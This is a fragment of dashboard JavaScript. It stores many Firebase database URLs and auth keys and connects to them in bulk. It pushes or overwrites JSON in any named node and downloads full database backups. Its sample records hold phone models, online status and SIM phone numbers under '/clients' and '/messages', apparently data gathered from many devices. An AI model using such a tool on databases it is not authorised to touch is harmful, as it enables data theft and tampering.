      if (!existing.length) {
        try { existing = JSON.parse(localStorage.getItem('flixy_accounts') || '[]'); } catch {}
      }
      const byUrl = new Map(existing.map(x => [String(x.url || '').replace(/\/$/, '').toLowerCase(), x]));
      parsed.forEach((item, idx) => {
        const normKey = item.url.toLowerCase();
        byUrl.set(normKey, {
          id: Date.now() + idx,
          url: item.url,
          key: item.key || defaultKey,
          date: new Date().toLocaleString()
        });
      });
      const mergedList = [...byUrl.values()];
      try {
        localStorage.setItem('flixy_accounts', JSON.stringify(mergedList));
        window.dispatchEvent(new CustomEvent('prox:firebase-accounts-updated', { detail: mergedList }));
      } catch {}
      if (typeof saveAccountsFn === 'function') saveAccountsFn(mergedList);
      try {
        const ctrl = new AbortController();
        const t = setTimeout(() => ctrl.abort(), 6000);
        const tk = localStorage.getItem('prox_dashboard_token') || localStorage.getItem('prox_v3_tok') || '';
        const hdrs = { 'Content-Type': 'application/json' };
        if (tk) hdrs['Authorization'] = 'Bearer ' + tk;
        await fetch('/api/v1/accounts/bulk', {
          method: 'POST',
          headers: hdrs,
          body: JSON.stringify({ urls: parsed.map(x => x.url), auth_key: defaultKey }),
          signal: ctrl.signal
        }).finally(() => clearTimeout(t));
      } catch {}

      status.textContent = `✅ Saved ${parsed.length} Firebase URL(s)!`;
      if (autoConnect) {
        dismiss();
        if (typeof connectAllFn === 'function') {
          connectAllFn(mergedList);
        } else {
          window.location.href = '/all';
        }
      }
    };

    addAndConnectBtn.addEventListener('click', () => processBulk(true));
    saveOnlyBtn.addEventListener('click', () => processBulk(false));

    // --- TAB 2: FIREBASE CLOUD JSON UPLOAD & FULL DB BACKUP ---
    const cloudSub = document.createElement('p');
    cloudSub.className = 'prox-modal-sub';
    cloudSub.textContent = 'Upload or push JSON data directly into any Firebase Database (/clients, /messages, etc.), or download a full JSON backup of a connected Firebase database:';
    cloudContainer.append(cloudSub);

    const dbUrlInp = document.createElement('input');
    dbUrlInp.type = 'text';
    dbUrlInp.className = 'prox-modal-input';
    dbUrlInp.style.cssText = 'width:100%;margin-bottom:8px;font-family:monospace';
    dbUrlInp.placeholder = 'https://your-project-default-rtdb.firebaseio.com';
    try {
      const saved = JSON.parse(localStorage.getItem('flixy_accounts') || '[]');
      if (saved[0] && saved[0].url) dbUrlInp.value = saved[0].url;
    } catch {}

    const cloudMetaRow = document.createElement('div');
    cloudMetaRow.style.cssText = 'display:grid;grid-template-columns:1fr 1fr 1fr;gap:8px;margin-bottom:8px';

    const dbKeyInp = document.createElement('input');
    dbKeyInp.type = 'password';
    dbKeyInp.className = 'prox-modal-input';
    dbKeyInp.placeholder = 'Auth Key';
    dbKeyInp.value = '';

    const nodePathInp = document.createElement('input');
    nodePathInp.type = 'text';
    nodePathInp.className = 'prox-modal-input';
    nodePathInp.placeholder = 'Node path (e.g. clients)';
    nodePathInp.value = 'clients';

    const methodSel = document.createElement('select');
    methodSel.className = 'prox-modal-input';
    methodSel.innerHTML = '<option value="PATCH">PATCH (Safe Merge)</option><option value="PUT">PUT (Overwrite Node)</option>';

    cloudMetaRow.append(dbKeyInp, nodePathInp, methodSel);
    cloudContainer.append(dbUrlInp, cloudMetaRow);

    const jsonFileLabel = document.createElement('label');
    jsonFileLabel.style.cssText = 'display:flex;align-items:center;justify-content:space-between;padding:9px 12px;border-radius:10px;border:1px dashed rgba(16,185,129,0.45);background:rgba(16,185,129,0.08);cursor:pointer;margin-bottom:8px;font-size:11.5px;font-weight:700;color:#34d399';
    jsonFileLabel.innerHTML = '<span>📄 Load .JSON File from Device to Upload</span><span style="padding:3px 8px;border-radius:6px;background:rgba(16,185,129,0.2)">Browse .JSON</span>';
    const jsonFileInp = document.createElement('input');
    jsonFileInp.type = 'file';
    jsonFileInp.accept = '.json';
    jsonFileInp.style.display = 'none';
    jsonFileLabel.append(jsonFileInp);
    cloudContainer.append(jsonFileLabel);

    const jsonArea = document.createElement('textarea');
    jsonArea.className = 'prox-modal-input';
    jsonArea.rows = 5;
    jsonArea.style.cssText = 'width:100%;font-family:monospace;font-size:11.5px;margin-bottom:10px';
    jsonArea.placeholder = '{\n  "device_01": { "name": "Vivo Y21", "status": "online", "verifiedSim0": "9876543210" }\n}';
    cloudContainer.append(jsonArea);

    jsonFileInp.addEventListener('change', async (ev) => {
      const f = ev.target.files && ev.target.files[0];
      if (!f) return;
      const txt = await f.text();
      jsonArea.value = txt;
      cloudStatus.textContent = `📄 Loaded ${f.name} (${txt.length} bytes). Ready to upload!`;
    });

    const cloudActRow = document.createElement('div');
    cloudActRow.style.cssText = 'display:flex;gap:8px;flex-wrap:wrap';
    const uploadJsonBtn = document.createElement('button');
    uploadJsonBtn.type = 'button';
    uploadJsonBtn.className = 'prox-modal-btn prox-modal-primary';
    uploadJsonBtn.style.flex = '1';
    uploadJsonBtn.textContent = '☁️ Upload JSON to Firebase';

    const backupBtn = document.createElement('a');
    backupBtn.className = 'prox-modal-btn';
    backupBtn.style.cssText = 'text-decoration:none;display:inline-flex;align-items:center;justify-content:center';
    backupBtn.href = '/api/v1/firebase/backup?account=1';
    backupBtn.download = 'prox_firebase_backup.json';
    backupBtn.textContent = '📥 Download DB Backup (.JSON)';

    const cloudStatus = document.createElement('div');
    cloudStatus.className = 'prox-modal-status';
    cloudStatus.textContent = 'Select target Firebase URL, node path, and JSON payload above.';

    cloudActRow.append(uploadJsonBtn, backupBtn);
    cloudContainer.append(cloudActRow, cloudStatus);

    uploadJsonBtn.addEventListener('click', async () => {
      const targetUrl = dbUrlInp.value.trim();
      if (!targetUrl) {
        cloudStatus.textContent = '⚠️ Enter target Firebase Database URL!';
        return;
      }
      let parsedJson;
      try {
        parsedJson = JSON.parse(jsonArea.value || '{}');
      } catch (e) {
        cloudStatus.textContent = '❌ Invalid JSON syntax: ' + e.message;
        return;
      }
      uploadJsonBtn.disabled = true;
      uploadJsonBtn.textContent = '⏳ Uploading...';
      try {
        const r = await fetch('/api/v1/firebase/upload', {
          method: 'POST',
          headers:_proxAuthHdr({ 'Content-Type': 'application/json' }),
          body: JSON.stringify({
            database_url: targetUrl,
            auth_key: dbKeyInp.value.trim(),
            node_path: nodePathInp.value.trim() || 'clients',
            method: methodSel.value,
            data: parsedJson
          })
        });
        const d = await r.json();
        if (!r.ok) throw new Error(d.detail || 'Upload failed');
        cloudStatus.textContent = `✅ Uploaded ${d.records_uploaded} top-level key(s) to ${d.host}${d.node_path} (${d.method})!`;
      } catch (e) {
        cloudStatus.textContent = '❌ ' + e.message;
      } finally {
        uploadJsonBtn.disabled = false;
        uploadJsonBtn.textContent = '☁️ Upload JSON to Firebase';
      }
    });

    const switchTab = (tabName) => {
      if (tabName === 'cloud') {
        bulkContainer.style.display = 'none';
        cloudContainer.style.display = 'block';
        tabCloudBtn.className = 'prox-modal-btn prox-modal-primary';
        tabBulkBtn.className = 'prox-modal-btn';
      } else {
        bulkContainer.style.display = 'block';
        cloudContainer.style.display = 'none';
        tabBulkBtn.className = 'prox-modal-btn prox-modal-primary';
        tabCloudBtn.className = 'prox-modal-btn';
      }
    };
    tabBulkBtn.addEventListener('click', () => switchTab('bulk'));
    tabCloudBtn.addEventListener('click', () => switchTab('cloud'));
    if (initialTab === 'cloud') switchTab('cloud');
  };

  window.proxOpenUploadStudioModal = (tab = 'cloud') => {
    window.proxOpenBulkConnectModal(null, null, null, tab);
  };

const observer=new MutationObserver(()=>{
   clearTimeout(window.__proxLayoutTimer);
   window.__proxLayoutTimer=setTimeout(mountFilter,150);
 });
 observer.observe(document.body,{childList:true,subtree:true});
 mountFilter();
})();
